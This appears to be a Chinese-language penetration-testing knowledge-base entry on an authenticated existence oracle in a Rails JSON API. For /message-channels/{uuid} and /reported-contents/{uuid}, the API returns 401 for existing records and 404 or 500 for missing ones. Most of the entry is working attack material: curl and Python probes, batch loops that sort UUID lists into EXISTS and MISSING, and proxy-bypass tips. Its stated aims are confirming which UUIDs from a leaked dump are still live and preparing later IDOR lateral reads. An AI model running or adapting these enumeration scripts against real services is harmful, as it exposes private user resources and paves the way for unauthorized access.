# Rails JSON API 认证后资源存在性 oracle
# GET /message-channels/{uuid} · /message-channels/{uuid}/users · /reported-contents/{uuid}

## 原理

目标 API 的控制器在「鉴权通过」之后，按主键加载资源、再判断归属：

- 记录存在 + 不属于当前用户 → 401（Unauthorized / Not authorized）
- 记录不存在 → 404（Not found）或 500（Internal server error，取决于实现）

因此任意普通用户 Bearer + 一个 UUID，就能判定该 UUID 是否对应线上真实私有资源。
接口本身**不返回**频道内容、成员列表、举报正文，属于存在性/元数据泄露。

| 路径 | 记录存在（他人资源） | 记录不存在（随机 v4） |
|---|---|---|
| GET /message-channels/{id} | 401 `{"errors":["Unauthorized"],"code":null}` | 404 `{"errors":["Not found"],"code":null}` |
| GET /message-channels/{id}/users | 401 `{"errors":["Unauthorized"],"code":null}` | 404 `{"errors":["Not found"],"code":null}` |
| GET /reported-contents/{id} | 401 `{"errors":["Not authorized"]}` | 500 `{"errors":["Internal server error"]}` |

## 前置条件

- 任意有效普通用户 Bearer（Auth0 access_token，`aud` = 目标 API；低权 `admin=false` 足够）。
- 已知或可枚举的候选资源 UUID（泄露 dump、日志、前端接口响应）。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`，python requests 用 `trust_env=False`。

## 复现（curl）

```bash
H=https://<HOST>
T="Authorization: Bearer <USER_ACCESS_TOKEN>"

# 0) 基线对照：不带 Bearer 时应为 401 Missing or invalid JWT（说明 oracle 在登录之后）
curl -sk --noproxy '*' -D - "$H/message-channels/<ANY_UUID>"

# 1) message-channels 阴性：随机 v4 → 404
RAND=$(python -c 'import uuid;print(uuid.uuid4())')
curl -sk --noproxy '*' -D - -H "$T" -H 'Accept: application/json' "$H/message-channels/$RAND"

# 2) message-channels 阳性：真实 UUID → 401 Unauthorized
curl -sk --noproxy '*' -D - -H "$T" -H 'Accept: application/json' "$H/message-channels/<REAL_CHANNEL_UUID>"

# 3) 成员列表同族：真实 → 401，随机 → 404
curl -sk --noproxy '*' -D - -H "$T" "$H/message-channels/<REAL_CHANNEL_UUID>/users"

# 4) reported-contents：真实 → 401 Not authorized，随机 v4 → 500 Internal server error
curl -sk --noproxy '*' -D - -H "$T" "$H/reported-contents/<REAL_REPORT_UUID>"
curl -sk --noproxy '*' -D - -H "$T" "$H/reported-contents/$RAND"

# 5) 同源前端代理同样成立
curl -sk --noproxy '*' -D - -H "$T" "https://<FRONTEND_HOST>/api/proxy/message-channels/<REAL_CHANNEL_UUID>"
```

## 批量判定

```bash
while read id; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' \
         -H "$T" "$H/message-channels/$id")
  case $code in
    401) echo "$id EXISTS"  ;;
    404) echo "$id MISSING" ;;
    *)   echo "$id UNKNOWN(http=$code)" ;;
  esac
  sleep 0.3
done < channel_ids.txt

# reported-contents：401=EXISTS，500=MISSING，其它=UNKNOWN
while read id; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' \
         -H "$T" "$H/reported-contents/$id")
  case $code in
    401) echo "$id EXISTS"  ;;
    500) echo "$id MISSING" ;;
    *)   echo "$id UNKNOWN(http=$code)" ;;
  esac
  sleep 0.3
done < report_ids.txt
```

python 要点（强制直连）：

```python
import requests, uuid
s = requests.Session(); s.trust_env = False; s.verify = False
H = "https://<HOST>"; HDR = {"Authorization": "Bearer <TOKEN>", "Accept": "application/json"}

def probe(path):
    return s.get(H + path, headers=HDR, timeout=15).status_code

assert probe("/message-channels/" + str(uuid.uuid4())) == 404   # 阴性基线
print(probe("/message-channels/<REAL_CHANNEL_UUID>"))          # 期望 401
```

## 判据

三条齐备才成立：

1. 随机 v4 UUID → 404（message-channels）/ 500（reported-contents）；
2. 真实 UUID → 401；
3. 同一真实 UUID 的单字符/末位 nibble 变异 → 回到 404/500（排除「格式导致」的替代解释）。

## 失败常见原因

- 未带 Bearer：全部 401 `Missing or invalid JWT`，看不到分叉（这是最常见误判）。
- 走了本地代理/TUN，拿到代理拦截页；补 `--noproxy '*'` / `trust_env=False`。
- 打的是需要「资源加载前先认证」的嵌套路由，存在与不存在都 401，无 oracle。
- 目标已修复为统一 401 或统一 404。
- UUID 大小写、截断、带 `{}` 导致路由不匹配（404 ≠ 不存在）。
- 资源已被物理删除（正常的 MISSING）。
- 把 reported-contents 的 500 当作接口故障而漏掉阳性信号——先跑随机 UUID 基线确认 500 是固定形态。

## 价值与边界

1. **在线性确认**：把 dump / 日志里拿到的 400 个 message_channels、250 个 reported_contents UUID 逐条打到线上，确认哪些记录仍在库。
2. **为 IDOR 铺路**：已确认存在的 ID 在后续拿到有效 JWT 时可直接用于横向读取，无需盲猜 UUID。
3. **不要过度定级**：接口不返回业务字段，单独不可导出用户邮箱/手机号，按「认证后信息泄露（存在性/元数据）」定级。

## 同族条目

- 同产品、无需登录的 `/orders/{uuid}` 存在性 oracle（401 Missing or invalid JWT vs 404）：见 KB `rails-orders-id-unauth-existence-oracle-401-404`。两者互补：/orders 零凭据可判定；本条目需要普通 Bearer，覆盖 /message-channels 与 /reported-contents。